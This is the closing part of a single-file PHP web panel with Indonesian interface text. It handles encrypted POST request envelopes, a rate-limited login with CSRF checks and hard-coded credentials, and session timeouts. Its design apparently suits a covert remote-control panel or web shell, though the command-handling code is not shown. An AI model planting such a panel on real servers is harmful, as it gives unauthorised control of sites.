    $req = env_decrypt(isset($_POST['d']) ? $_POST['d'] : $_POST['m']);
    if ($req === null) jout(['ok' => false, 'e' => 'Envelope tidak valid'], 400);
    try {
        jout(dispatch_api($req));
    } catch (Throwable $e) {
        jout(['ok' => false, 'e' => $e->getMessage()], 500);
    }
}

/* login POST (form biasa) */
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $err = '';
    $csrf = (string)($_POST['csrf'] ?? '');
    if (!hash_equals((string)($_SESSION['csrf'] ?? ''), $csrf)) {
        $err = 'Sesi login kedaluwarsa. Muat ulang halaman.';
    } else {
        $retry = login_guard_retry();
        if ($retry > 0) {
            $err = 'Terlalu banyak percobaan login. Coba lagi dalam ' . $retry . ' detik.';
        } else {
            $u = (string)($_POST['u'] ?? '');
            $p = (string)($_POST['p'] ?? '');
            if ($u === AUTH_USER && password_verify($p, AUTH_HASH)) {
                login_guard_clear();
                session_regenerate_id(true);
                $_SESSION['auth'] = true;
                $_SESSION['pad'] = bin2hex(random_bytes(32));
                $_SESSION['csrf'] = bin2hex(random_bytes(16));
                $_SESSION['dl'] = [];
                $_SESSION['seen'] = time();
                header('Location: ' . self_url(), true, 302);
                exit;
            }
            login_guard_fail();
            usleep(400000);
            $err = 'Username atau password salah.';
        }
    }
    render_login($err);
    exit;
}

if (!is_auth()) { render_login(''); exit; }
if ((time() - (int)($_SESSION['seen'] ?? 0)) > IDLE_TIMEOUT) {
    $_SESSION = [];
    header('Location: ' . self_url(), true, 302);
    exit;
}
$_SESSION['seen'] = time();
render_panel();
